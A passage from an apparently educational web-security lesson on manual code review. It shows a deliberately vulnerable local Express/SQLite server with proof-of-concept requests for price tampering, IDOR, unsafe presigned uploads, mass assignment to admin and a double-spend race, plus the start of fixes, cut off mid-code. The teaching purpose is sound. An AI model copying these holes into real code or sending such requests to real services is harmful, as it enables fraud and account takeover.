<li><strong>1. Presigned upload paths &amp; unowned object keys (found during course authoring, reproduced in a local MinIO lab, no production exploitation observed):</strong> A comment in the codebase stated that dangerous uploads were <em>"rejected on every upload path."</em> Yet tracing all upload entrypoints revealed two newer presigned-URL paths (<code>POST /files/presign</code> and <code>presignAttachment</code>) that signed client-declared <code>ContentType</code> values directly (allowing active <code>HTML</code>/<code>SVG</code>/<code>JS</code> types) without calling <code>assertSafeUploadType</code>. Worse, <code>/files/upload/presign-r2/complete</code> validated only a regex <code>^video/...</code> on the client-supplied object <code>key</code> without verifying ownership, so a queued expiry cleanup in <code>cron.service.ts</code> could delete another user's object. <em>Review lesson:</em> never trust a comment — trace <strong>every</strong> caller to a dangerous sink and check object ownership in both the API handler and the background job.</li>
<li><strong>2. OAuth account merge keeping an attacker's password (found by reading source code, not observed in production):</strong> In <code>oauthRegister</code>, if an attacker pre-registered an account with someone else's email + password (unverified, so login was blocked), and the real owner later signed in with Google/Facebook/Apple, the code merged the accounts, set <code>emailVerified: true</code>, and <em>kept the old password</em> — letting the attacker log in afterwards ("pre-account hijacking"). No static scanner flags this; only reading the authentication state transition catches it.</li>
<li><strong>3. Stale privacy list at WebSocket disconnect (reproduced in lab):</strong> A messaging socket cached the audience list when a user connected; if user A blocked user B mid-session and then closed the app, the disconnect handler still sent "A went offline" to B because it trusted cached state instead of re-checking blocking rules at send time.</li>
<li><strong>4. Client vs. server validation drift on mobile registration:</strong> The iOS client enabled the submit button at 8 characters while the server route required 12 characters plus upper/lower/digit/symbol. Client validation is strictly for user experience (UX); the server holds the real rule, and the client should mirror the server's exact specification rather than inventing its own threshold.</li>
</ul>
</div>

<h3>3. Following data flow: Source &rarr; Trust Boundary &rarr; Guard &rarr; Sink</h3>
<p>Data-flow review turns a 100-file repository into a clear pipeline. Every time you read a route or service, picture four layers stacked from outside to inside:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1 · Untrusted Sources</span><span class="lz-v">Everything the caller can tamper with using DevTools, <code>curl</code>, or a proxy: <code>req.body</code>, <code>req.query</code>, <code>req.params</code>, <code>req.headers</code> (except proxy-stripped values), <code>req.cookies</code>, uploaded filenames, MIME <code>Content-Type</code> (the file-type label such as <code>image/png</code> or <code>text/html</code>), and webhook payloads before signature verification.</span></div>
<div class="lz-layer"><span class="lz-k">2 · Trust Boundary</span><span class="lz-v">The exact point where bytes enter your server process. Cross this line with a strict rule: <strong>nothing from Layer 1 is trusted</strong> until parsed, validated, and paired with server-side identity.</span></div>
<div class="lz-layer"><span class="lz-k">3 · Guards &amp; Server Truth</span><span class="lz-v">Authentication (<code>session.userId</code> verified via signed cookie or JWT — a signed token carrying verified claims like <code>userId</code>, <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Lesson 4.3</a> — plus version check), authorisation (role + per-record ownership), allow-list schema parsing, canonical database lookups (prices, quotas, statuses), and central helpers (<code>safePresignContentType</code>, <code>keyBelongsToUser</code>).</span></div>
<div class="lz-layer"><span class="lz-k">4 · Sensitive Sinks</span><span class="lz-v">Actions that can hurt users or the business if reached by unguarded data: SQL/ORM queries, wallet/balance updates, <code>DELETE</code>/object-storage removal, presigned URL generation, outbound HTTP (<code>fetch</code>/SSRF — tricking your server into calling internal URLs, <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>), HTML rendering, <code>child_process</code>, and privilege/password changes.</span></div>
</div>

<p>Experienced reviewers combine <strong>two directions of tracing</strong> so nothing slips between files:</p>
<ul>
<li><strong>Forward tracing (Source &rarr; Sink):</strong> Start at a route handler (e.g., <code>POST /api/orders</code>) and follow every field extracted from <code>req.body</code>, <code>req.query</code>, and <code>req.params</code> into services, helper utilities, database writes, and background jobs. Ask at each hop: <em>"Was this field validated? Could it be an object, a negative number, an empty string, or someone else's ID?"</em></li>
<li><strong>Backward tracing (Sink &rarr; Source):</strong> Start by grepping for dangerous sinks across the entire repo — such as <code>PutObjectCommand</code>, <code>DeleteObjectCommand</code>, <code>&#36;queryRaw</code>, <code>UPDATE wallets</code>, <code>res.redirect</code>, <code>fetch(</code>, or <code>password</code> updates — and walk backward to every caller. Backward tracing is how you catch the <em>second</em> upload route or the <em>forgotten</em> admin endpoint that bypassed the central helper!</li>
</ul>

<p>Below is a quick reference table of the <strong>six most common client-trust flaws</strong> you should hunt in every Node/Express/Next.js codebase (mapping directly to <strong>A01:2025 Broken Access Control</strong>, <strong>A06:2025 Insecure Design</strong>, and <strong>A07:2025 Authentication Failures</strong>):</p>

<table>
<thead>
<tr><th>Client-trust pattern</th><th>What vulnerable code looks like</th><th>What an attacker sends</th><th>How to fix at the root</th></tr>
</thead>
<tbody>
<tr><td><strong>1. Price / quantity / discount from client</strong></td><td><code>const total = req.body.unitPrice * req.body.quantity</code></td><td><code>unitPrice: 1</code> or <code>quantity: -3</code> (credits wallet!)</td><td>Read <code>unit_price</code> from DB by <code>productId</code>; require integer <code>1 &lt;= qty &lt;= max</code>; debit atomically with <code>balance &gt;= total</code></td></tr>
<tr><td><strong>2. Identity / owner ID from client — IDOR</strong> (changing an ID in a request to read or modify someone else's data, <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Lesson 3.1</a>)</td><td><code>const payer = req.body.userId || req.user.id</code></td><td><code>userId: "u-victim"</code> with the attacker's own Bearer token (login token sent in the <code>Authorization: Bearer ...</code> header)</td><td>Always derive actor strictly from verified session (<code>req.user.id</code>); ignore client <code>userId</code></td></tr>
<tr><td><strong>3. Mass assignment / hidden fields</strong> (sending extra fields to overwrite protected DB columns, <a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Lesson 3.3</a>)</td><td><code>db.users.update({ data: { ...req.body } })</code></td><td><code>{"displayName":"An","role":"admin","emailVerified":true}</code></td><td>Allow-list exact editable fields (e.g., <code>const { displayName } = parsed</code>)</td></tr>
<tr><td><strong>4. Upload Content-Type &amp; object key</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>)</td><td>Signs <code>req.body.contentType</code> directly; <code>complete</code> only regex-checks <code>key</code></td><td><code>contentType: "image/svg+xml"</code>; <code>key: "users/victim/v.mp4"</code></td><td>Route every upload/presign path through one safe content-type normaliser; ideally generate the storage key on the server (UUID saved in DB) so the client never sends a raw key, and enforce <code>keyBelongsToUser</code> in handler + cron</td></tr>
<tr><td><strong>5. Workflow / payment state from client</strong></td><td><code>if (req.body.clientStatus === 'PAID')</code> or client jumps straight to step 3</td><td>Sends <code>clientStatus: "PAID"</code> on a <code>PENDING</code> order</td><td>Enforce state transitions on the server using the persisted DB row + verified payment webhook</td></tr>
<tr><td><strong>6. Stale trust (cached state / unverified merge)</strong></td><td>Uses <code>socket.data</code> audience from connect time; merges OAuth keeping old password</td><td>Blocks mid-session; pre-registers victim's email before victim uses Google login</td><td>Re-check privacy/version state at use time; wipe unverified password on OAuth merge</td></tr>
</tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Trap — assuming "our React UI does not send that field, so it cannot arrive."</strong> The browser is <strong>attacker-controlled territory</strong>. Anyone can open the Network tab, click <em>Copy as cURL</em>, add <code>"role": "admin"</code>, <code>"unitPrice": 0</code>, or <code>"userId": "u-binh"</code>, and hit Enter in three seconds. Disabled buttons, hidden <code>&lt;input type="hidden"&gt;</code> fields, Zod schemas (a TypeScript schema validation library) running only in React, and multi-step wizard state stored in client JavaScript provide <strong>zero</strong> security enforcement — they are UI ergonomics only. Always review every HTTP endpoint as if the caller is a raw <code>curl</code> script written by an adversary.</p></div>

<h3>4. Hands-on Step 1: Mapping an unfamiliar codebase in 10 seconds</h3>
<p>When you open a project with dozens of route files for the first time, start by building an <strong>Entrypoint &amp; Data-Flow Map</strong> so you know where to spend your human attention. You can use <code>git grep</code> directly or run a tiny zero-dependency Node.js script that works identically on macOS, Linux, and Windows.</p>

<div class="callout warn"><strong>Ethics &amp; safety rule for all demos in this lesson:</strong> Every demo in this lesson creates an isolated temporary folder in your OS temp directory or starts a temporary HTTP server bound strictly to <code>127.0.0.1</code> (loopback) with an in-memory SQLite database, then closes and cleans up immediately in <code>finally</code>. Never test exploits, tamper with prices, or probe endpoints on any website, university portal, or company system you do not own or have explicit written permission to audit.</div>

<p>Quick JavaScript note before reading Demo 1: <code>src.matchAll(ROUTE_RE)</code> returns an iterator over every regex match including capture groups (<code>m[1]</code> HTTP method, <code>m[2]</code> route path, <code>m[3]</code> middleware arguments); stripping <code>//...</code> comments via <code>line.replace(/&#92;/&#92;/.*&#36;/, '')</code> prevents comments from causing noisy false positives in our review queue.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-3-ra-soat/01-dataflow-map.mjs</span>
<span class="tok-comment">// Builds a realistic mini Express codebase in a temp folder and maps</span>
<span class="tok-comment">// Entrypoints -&gt; Sources (client input) -&gt; Sinks (sensitive actions)</span>
<span class="tok-comment">// so a human reviewer knows exactly which lines to inspect first.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

function createSampleRepo(rootDir) {
  const files = {
    'src/routes/orders.js': &#96;
import { Router } from 'express';
import { requireAuth } from '../middleware/auth.js';
import { db } from '../db.js';
export const router = Router();

// Route 1: Creates an order - reads price &amp; userId from req.body!
router.post('/api/orders', requireAuth, async (req, res) =&gt; {
  const { userId, productId, unitPrice, quantity } = req.body;
  const total = unitPrice * quantity;
  await db.exec('UPDATE wallets SET balance = balance - ' + total + ' WHERE user_id = ' + userId);
  res.json({ ok: true, total });
});

// Route 2: Admin export - MISSING requireAuth / requireAdmin!
router.get('/api/admin/orders/export', async (req, res) =&gt; {
  const { format } = req.query;
  res.json({ format, rows: [] });
});
&#96;.trimStart(),
    'src/routes/uploads.js': &#96;
import { Router } from 'express';
import { requireAuth } from '../middleware/auth.js';
export const router = Router();

router.post('/api/uploads/presign', requireAuth, async (req, res) =&gt; {
  const { contentType, filename } = req.body;
  // Signs client-supplied contentType directly without allow-list
  const url = createPresignedUrl({ contentType, filename });
  res.json({ url });
});

router.post('/api/uploads/complete', requireAuth, async (req, res) =&gt; {
  const { key } = req.body;
  await queueCleanupJob({ key, ownerId: req.user.id });
  res.json({ queued: true });
});
&#96;.trimStart(),
    'src/routes/profile.js': &#96;
import { Router } from 'express';
import { requireAuth } from '../middleware/auth.js';
import { db } from '../db.js';
export const router = Router();

// Mass assignment: spreads whole req.body into update
router.patch('/api/profile', requireAuth, async (req, res) =&gt; {
  await db.users.update({ where: { id: req.user.id }, data: { ...req.body } });
  res.json({ ok: true });
});
&#96;.trimStart(),
    'src/routes/health.js': &#96;
import { Router } from 'express';
export const router = Router();

router.get('/api/health', (req, res) =&gt; {
  res.json({ status: 'ok' });
});
&#96;.trimStart(),
  };

  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(rootDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf8');
  }
}

function walkJsFiles(dir, baseDir = dir) {
  const out = [];
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) out.push(...walkJsFiles(full, baseDir));
    else if (entry.name.endsWith('.js')) out.push({ full, rel: path.relative(baseDir, full) });
  }
  return out.sort((a, b) =&gt; a.rel.localeCompare(b.rel));
}

const SOURCE_RE = /&#92;b(req&#92;.body|req&#92;.query|req&#92;.params|req&#92;.headers|req&#92;.cookies)&#92;b/g;
const CLIENT_TRUST_RE = /&#92;b(unitPrice|price|total|discount|role|isAdmin|userId|contentType|key)&#92;b/g;
const SINK_RE = /&#92;b(db&#92;.exec|db&#92;.query|&#92;$queryRaw|createPresignedUrl|queueCleanupJob|users&#92;.update|execFile|exec|fs&#92;.unlink)&#92;b/g;
const ROUTE_RE = /router&#92;.(get|post|put|patch|delete)&#92;(&#92;s*['"]([^'"]+)['"]([^)]*)&#92;)/g;

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-3-map-'));
try {
  createSampleRepo(tmpDir);
  const files = walkJsFiles(tmpDir);

  console.log('=== STEP 1: ENTRYPOINT &amp; AUTH MAP ===');
  for (const f of files) {
    const src = fs.readFileSync(f.full, 'utf8');
    for (const m of src.matchAll(ROUTE_RE)) {
      const method = m[1].toUpperCase();
      const routePath = m[2];
      const args = m[3];
      const hasAuth = /requireAuth|authenticate/.test(args);
      const isPublicExpected = routePath === '/api/health';
      const flag = hasAuth ? 'AUTH' : (isPublicExpected ? 'PUBLIC-OK' : 'REVIEW: NO-AUTH');
      console.log(&#96;[&#36;{flag}] &#36;{method.padEnd(6)} &#36;{routePath.padEnd(26)} (&#36;{f.rel})&#96;);
    }
  }

  console.log('&#92;n=== STEP 2: HUMAN REVIEW QUEUE (SOURCE -&gt; TRUST -&gt; SINK) ===');
  for (const f of files) {
    const lines = fs.readFileSync(f.full, 'utf8').split('&#92;n');
    const sources = new Set();
    const trustFields = new Set();
    const sinks = [];
    lines.forEach((line, idx) =&gt; {
      const codeOnly = line.replace(/&#92;/&#92;/.*$/, '');
      for (const m of codeOnly.matchAll(SOURCE_RE)) sources.add(m[1]);
      if (/req&#92;.(body|query|params)/.test(codeOnly)) {
        for (const m of codeOnly.matchAll(CLIENT_TRUST_RE)) trustFields.add(m[1]);
      }
      for (const m of codeOnly.matchAll(SINK_RE)) sinks.push(&#96;&#36;{m[1]}@L&#36;{idx + 1}&#96;);
    });
    if (sources.size === 0 &amp;&amp; sinks.length === 0) continue;
    console.log(&#96;File: &#36;{f.rel}&#96;);
    console.log(&#96;  Sources     : &#36;{[...sources].join(', ') || '(none)'}&#96;);
    console.log(&#96;  Trust alerts: &#36;{[...trustFields].join(', ') || '(inspect spread/destructure)'}&#96;);
    console.log(&#96;  Sinks       : &#36;{sinks.join(', ') || '(none)'}&#96;);
  }
} finally {
  fs.rmSync(tmpDir, { recursive: true, force: true });
}</code></pre>

<p>Run <code>node chay/sec-10-3-ra-soat/01-dataflow-map.mjs</code>:</p>
<div class="out">=== STEP 1: ENTRYPOINT &amp; AUTH MAP ===
[PUBLIC-OK] GET    /api/health                (src/routes/health.js)
[AUTH] POST   /api/orders                (src/routes/orders.js)
[REVIEW: NO-AUTH] GET    /api/admin/orders/export   (src/routes/orders.js)
[AUTH] PATCH  /api/profile               (src/routes/profile.js)
[AUTH] POST   /api/uploads/presign       (src/routes/uploads.js)
[AUTH] POST   /api/uploads/complete      (src/routes/uploads.js)

=== STEP 2: HUMAN REVIEW QUEUE (SOURCE -&gt; TRUST -&gt; SINK) ===
File: src/routes/orders.js
  Sources     : req.body, req.query
  Trust alerts: userId, unitPrice
  Sinks       : db.exec@L10
File: src/routes/profile.js
  Sources     : req.body
  Trust alerts: (inspect spread/destructure)
  Sinks       : users.update@L8
File: src/routes/uploads.js
  Sources     : req.body
  Trust alerts: contentType, key
  Sinks       : createPresignedUrl@L8, queueCleanupJob@L14</div>

<p>Look how immediately actionable that output is: within one second, you skipped <code>health.js</code> completely, spotted an unauthenticated admin export route (<code>[REVIEW: NO-AUTH] GET /api/admin/orders/export</code>), and received an exact human-review queue pointing to three files and four lines: <code>orders.js</code> (trusts <code>userId</code> and <code>unitPrice</code> right above <code>db.exec@L10</code>), <code>profile.js</code> (<code>req.body</code> reaches <code>users.update@L8</code> — inspect spread!), and <code>uploads.js</code> (<code>contentType</code> and <code>key</code> flow into <code>createPresignedUrl@L8</code> and <code>queueCleanupJob@L14</code>).</p>

<h3>5. Hands-on Step 2: Auditing and proving 6 client-trust &amp; concurrency flaws locally (vulnerable app)</h3>
<p>When you spot a suspicious data flow during review, never guess — <strong>prove it with a minimal local Proof of Concept (PoC)</strong>. Demo 2 launches a local HTTP + SQLite backend on <code>127.0.0.1:18561</code> containing six realistic bugs from our map and table — including the <code>PATCH /api/profile</code> mass-assignment path flagged in Demo 1 and a parallel TOCTOU double-spend race on the wallet balance (note: built-in <code>node:sqlite</code> runs without flags on Node &ge; 22.13 / 23.4, where an <code>ExperimentalWarning</code> is normal; on Node 22.5–22.12 pass <code>--experimental-sqlite</code>). Notice that every single request uses a valid authenticated Bearer token (<code>tok-an</code> or <code>tok-binh</code>) — authentication works, SQL is parameterised, yet all six business-logic and concurrency attacks succeed:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-3-ra-soat/02-audit-client-trust-vuln.mjs</span>
<span class="tok-comment">// Local-only demo (127.0.0.1:18561) demonstrating 6 real client-trust &amp; TOCTOU flaws</span>
<span class="tok-comment">// that automated scanners commonly miss and manual data-flow review catches.</span>
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18561;
const TOKENS = {
  'tok-an': { userId: 'u-an', role: 'student' },
  'tok-binh': { userId: 'u-binh', role: 'student' },
};

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, display_name TEXT NOT NULL, role TEXT NOT NULL);
  CREATE TABLE wallets (user_id TEXT PRIMARY KEY, balance INTEGER NOT NULL);
  CREATE TABLE products (id TEXT PRIMARY KEY, title TEXT NOT NULL, unit_price INTEGER NOT NULL);
  CREATE TABLE orders (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    owner_id TEXT NOT NULL,
    product_id TEXT NOT NULL,
    quantity INTEGER NOT NULL,
    total INTEGER NOT NULL,
    status TEXT NOT NULL
  );
  CREATE TABLE objects (key TEXT PRIMARY KEY, owner_id TEXT NOT NULL, content_type TEXT NOT NULL);

  INSERT INTO users VALUES ('u-an', 'An Nguyen', 'student'), ('u-binh', 'Binh Tran', 'student');
  INSERT INTO wallets VALUES ('u-an', 500000), ('u-binh', 500000);
  INSERT INTO products VALUES ('book-sec', 'Web Security Handbook', 200000);
  INSERT INTO orders (owner_id, product_id, quantity, total, status)
    VALUES ('u-an', 'book-sec', 1, 200000, 'PENDING');
  INSERT INTO objects VALUES ('users/u-binh/private-demo.mp4', 'u-binh', 'video/mp4');
&#96;);

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(data));
}

function getSession(req) {
  const auth = req.headers.authorization || '';
  const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
  return TOKENS[token] || null;
}

const server = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{PORT}&#96;);
  const session = getSession(req);
  if (!session) return sendJson(res, 401, { error: 'UNAUTHENTICATED' });

  <span class="tok-comment">// FLAW 1, 2 &amp; 6: Trusts unitPrice, quantity (can be negative!), userId, and non-atomic check-then-act (TOCTOU)</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders') {
    const body = await readJson(req);
    const payerId = body.userId || session.userId; <span class="tok-comment">// FLAW 2: trusts client userId</span>
    const total = body.unitPrice * body.quantity;  <span class="tok-comment">// FLAW 1: trusts client price &amp; sign</span>
    const wallet = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get(payerId);
    if (total &gt; 0 &amp;&amp; wallet.balance &lt; total) {
      return sendJson(res, 400, { error: 'INSUFFICIENT_BALANCE' });
    }
    <span class="tok-comment">// FLAW 6 (TOCTOU): Async gap (e.g. payment/DB I/O) between balance check and update</span>
    await new Promise((r) =&gt; setTimeout(r, 40));
    db.prepare('UPDATE wallets SET balance = balance - ? WHERE user_id = ?').run(total, payerId);
    const info = db.prepare(
      'INSERT INTO orders (owner_id, product_id, quantity, total, status) VALUES (?, ?, ?, ?, ?)'
    ).run(payerId, body.productId, body.quantity, total, 'PAID');
    return sendJson(res, 201, { orderId: Number(info.lastInsertRowid), payerId, total });
  }

  <span class="tok-comment">// FLAW 3A: Presign signs client-supplied ContentType without allow-list</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/presign') {
    const body = await readJson(req);
    return sendJson(res, 200, {
      signedContentType: body.contentType, <span class="tok-comment">// FLAW: accepts image/svg+xml or text/html!</span>
      key: &#96;users/&#36;{session.userId}/&#36;{body.filename}&#96;,
    });
  }

  <span class="tok-comment">// FLAW 3B: Complete &amp; cleanup trusts client key without ownership check</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/complete') {
    const body = await readJson(req);
    if (!/^users&#92;/.+&#92;.mp4$/.test(body.key || '')) {
      return sendJson(res, 400, { error: 'INVALID_KEY_FORMAT' });
    }
    <span class="tok-comment">// Simulated cleanup on failed validation deletes whatever key client passed!</span>
    const deleted = db.prepare('DELETE FROM objects WHERE key = ?').run(body.key);
    return sendJson(res, 200, { acceptedKey: body.key, cleanupDeletedRows: deleted.changes });
  }

  <span class="tok-comment">// FLAW 4: Download trusts client-supplied status flag instead of DB state</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders/1/download') {
    const body = await readJson(req);
    if (body.clientStatus === 'PAID') {
      return sendJson(res, 200, { downloadUrl: '/downloads/web-security-handbook.pdf', note: 'UNLOCKED_BY_CLIENT_FLAG' });
    }
    return sendJson(res, 403, { error: 'PAYMENT_REQUIRED' });
  }

  <span class="tok-comment">// FLAW 5: Mass assignment — spreads req.body directly into user profile update</span>
  if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
    const body = await readJson(req);
    const current = db.prepare('SELECT display_name, role FROM users WHERE id = ?').get(session.userId);
    const merged = { ...current, ...body }; <span class="tok-comment">// simulates ORM update({ data: { ...req.body } })</span>
    const nextName = merged.displayName ?? merged.display_name;
    db.prepare('UPDATE users SET display_name = ?, role = ? WHERE id = ?')
      .run(nextName, merged.role, session.userId);
    return sendJson(res, 200, { id: session.userId, displayName: nextName, role: merged.role });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

async function call(pathName, body, token = 'tok-an', method = 'POST') {
  const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT}&#36;{pathName}&#96;, {
    method,
    headers: { 'Content-Type': 'application/json', Authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify(body),
  });
  return { status: r.status, data: await r.json() };
}

await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r));
try {
  console.log('=== VULNERABLE SERVER AUDIT (127.0.0.1:18561) ===');
  console.log('Initial wallets:', JSON.stringify(db.prepare('SELECT user_id, balance FROM wallets ORDER BY user_id').all()));

  <span class="tok-comment">// PoC 1: Negative quantity + tampered price credits attacker's own wallet</span>
  const p1 = await call('/api/orders', { productId: 'book-sec', unitPrice: 100000, quantity: -3 });
  console.log('[FINDING 1 - Price/Qty tamper]   status=' + p1.status, JSON.stringify(p1.data));

  <span class="tok-comment">// PoC 2: Supplying victim's userId charges Binh's wallet using An's token</span>
  const p2 = await call('/api/orders', { userId: 'u-binh', productId: 'book-sec', unitPrice: 200000, quantity: 1 });
  console.log('[FINDING 2 - Client userId IDOR] status=' + p2.status, JSON.stringify(p2.data));

  <span class="tok-comment">// PoC 3A &amp; 3B: Active contentType signed + victim's object key deleted</span>
  const p3a = await call('/api/uploads/presign', { filename: 'badge.svg', contentType: 'image/svg+xml' });
  const p3b = await call('/api/uploads/complete', { key: 'users/u-binh/private-demo.mp4' });
  console.log('[FINDING 3A - Presign SVG/HTML]  status=' + p3a.status, JSON.stringify(p3a.data));
  console.log('[FINDING 3B - Unowned key del]   status=' + p3b.status, JSON.stringify(p3b.data));

  <span class="tok-comment">// PoC 4: Order #1 is still PENDING in DB, but client sends clientStatus=PAID</span>
  const p4 = await call('/api/orders/1/download', { clientStatus: 'PAID' });
  console.log('[FINDING 4 - Workflow bypass]    status=' + p4.status, JSON.stringify(p4.data));

  <span class="tok-comment">// PoC 5: Mass assignment on PATCH /api/profile escalates role from student to admin</span>
  const p5 = await call('/api/profile', { displayName: 'An', role: 'admin' }, 'tok-an', 'PATCH');
  console.log('[FINDING 5 - Mass assignment]    status=' + p5.status, JSON.stringify(p5.data));

  <span class="tok-comment">// PoC 6: TOCTOU race — Binh has 300000 left, sends 2 parallel 200000 orders -&gt; balance goes negative!</span>
  const [p6a, p6b] = await Promise.all([
    call('/api/orders', { productId: 'book-sec', unitPrice: 200000, quantity: 1 }, 'tok-binh'),
    call('/api/orders', { productId: 'book-sec', unitPrice: 200000, quantity: 1 }, 'tok-binh'),
  ]);
  const raceStatuses = [p6a.status, p6b.status].sort((a, b) =&gt; a - b);
  const binhAfter = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get('u-binh');
  console.log('[FINDING 6 - TOCTOU double-spend] statuses=' + JSON.stringify(raceStatuses) + ' binhBalance=' + binhAfter.balance);

  console.log('Final wallets:', JSON.stringify(db.prepare('SELECT user_id, balance FROM wallets ORDER BY user_id').all()));
  console.log('Final users:', JSON.stringify(db.prepare('SELECT id, role FROM users ORDER BY id').all()));
  console.log('Remaining objects:', JSON.stringify(db.prepare('SELECT key, owner_id FROM objects').all()));
} finally {
  server.close();
  db.close();
}</code></pre>

<p>Run <code>node chay/sec-10-3-ra-soat/02-audit-client-trust-vuln.mjs</code>:</p>
<div class="out">=== VULNERABLE SERVER AUDIT (127.0.0.1:18561) ===
Initial wallets: [{"user_id":"u-an","balance":500000},{"user_id":"u-binh","balance":500000}]
[FINDING 1 - Price/Qty tamper]   status=201 {"orderId":2,"payerId":"u-an","total":-300000}
[FINDING 2 - Client userId IDOR] status=201 {"orderId":3,"payerId":"u-binh","total":200000}
[FINDING 3A - Presign SVG/HTML]  status=200 {"signedContentType":"image/svg+xml","key":"users/u-an/badge.svg"}
[FINDING 3B - Unowned key del]   status=200 {"acceptedKey":"users/u-binh/private-demo.mp4","cleanupDeletedRows":1}
[FINDING 4 - Workflow bypass]    status=200 {"downloadUrl":"/downloads/web-security-handbook.pdf","note":"UNLOCKED_BY_CLIENT_FLAG"}
[FINDING 5 - Mass assignment]    status=200 {"id":"u-an","displayName":"An","role":"admin"}
[FINDING 6 - TOCTOU double-spend] statuses=[201,201] binhBalance=-100000
Final wallets: [{"user_id":"u-an","balance":800000},{"user_id":"u-binh","balance":-100000}]
Final users: [{"id":"u-an","role":"admin"},{"id":"u-binh","role":"student"}]
Remaining objects: []</div>

<p>Pause and read those last three lines. Using only normal authenticated JSON requests — with zero SQL injection and zero XSS payloads — An turned <code>500,000</code> into <code>800,000</code> by ordering <code>-3</code> copies, billed Binh <code>200,000</code> by passing <code>userId: "u-binh"</code>, obtained a presigned <code>image/svg+xml</code> upload, wiped Binh's private video (<code>Remaining objects: []</code>), unlocked an unpaid book with <code>clientStatus: "PAID"</code>, promoted themselves from <code>student</code> to <code>admin</code> via <code>PATCH /api/profile</code> mass assignment, and two parallel <code>200,000</code> orders against Binh's remaining <code>300,000</code> balance both succeeded (<code>[201,201]</code>), driving the wallet negative to <code>-100,000</code>.</p>

<h3>6. Hands-on Step 3: Fixing at the root ("server as single source of truth") and locking with regression tests</h3>
<p>The rule for fixing every client-trust bug is simple: <strong>treat the client as a request for intent, never as a source of truth.</strong> The client may say <em>"I want 1 copy of <code>book-sec</code>"</em>; the server decides <em>who</em> is asking (<code>session.userId</code>), <em>how much</em> it costs (from <code>products</code>), <em>whether</em> the balance is sufficient (inside an atomic <code>UPDATE ... WHERE balance &gt;= ?</code>), <em>what</em> safe MIME type gets signed, <em>who owns</em> an object key, and <em>whether</em> order #1 is actually <code>PAID</code> in the database.</p>

<p>Notice two clean defensive idioms in Demo 3 below: (1) destructuring allow-list <code>const { productId, quantity } = body</code> ignores any extra <code>userId</code> or <code>unitPrice</code> the attacker slips into JSON; (2) checking <code>debit.changes !== 1</code> on <code>UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance &gt;= ?</code> prevents both negative balances and classic check-then-act race conditions.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-3-ra-soat/03-audit-client-trust-fixed.mjs</span>
<span class="tok-comment">// Local-only demo (127.0.0.1:18562) fixing all 6 client-trust &amp; TOCTOU flaws by making</span>
<span class="tok-comment">// the server + database the single source of truth.</span>
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18562;
const TOKENS = {
  'tok-an': { userId: 'u-an', role: 'student' },
  'tok-binh': { userId: 'u-binh', role: 'student' },
};

const ACTIVE_TYPES = new Set([
  'text/html',
  'application/xhtml+xml',
  'image/svg+xml',
  'text/javascript',
  'application/javascript',
  'application/xml',
  'text/xml',
]);
const ACTIVE_EXT_RE = /&#92;.(html?|svg|js|mjs|xhtml|xml)$/i;

function safePresignContentType(declaredType, filename) {
  const norm = String(declaredType || '').split(';')[0].trim().toLowerCase();
  if (!norm || ACTIVE_TYPES.has(norm) || ACTIVE_EXT_RE.test(String(filename || ''))) {
    return 'application/octet-stream';
  }
  return norm;
}

function keyBelongsToUser(key, userId) {
  const s = String(key || '');
  if (s.includes('..') || s.includes('&#92;&#92;')) return false;
  return s.startsWith(&#96;users/&#36;{userId}/&#96;);
}

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, display_name TEXT NOT NULL, role TEXT NOT NULL);
  CREATE TABLE wallets (user_id TEXT PRIMARY KEY, balance INTEGER NOT NULL);
  CREATE TABLE products (id TEXT PRIMARY KEY, title TEXT NOT NULL, unit_price INTEGER NOT NULL);
  CREATE TABLE orders (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    owner_id TEXT NOT NULL,
    product_id TEXT NOT NULL,
    quantity INTEGER NOT NULL,
    total INTEGER NOT NULL,
    status TEXT NOT NULL
  );
  CREATE TABLE objects (key TEXT PRIMARY KEY, owner_id TEXT NOT NULL, content_type TEXT NOT NULL);

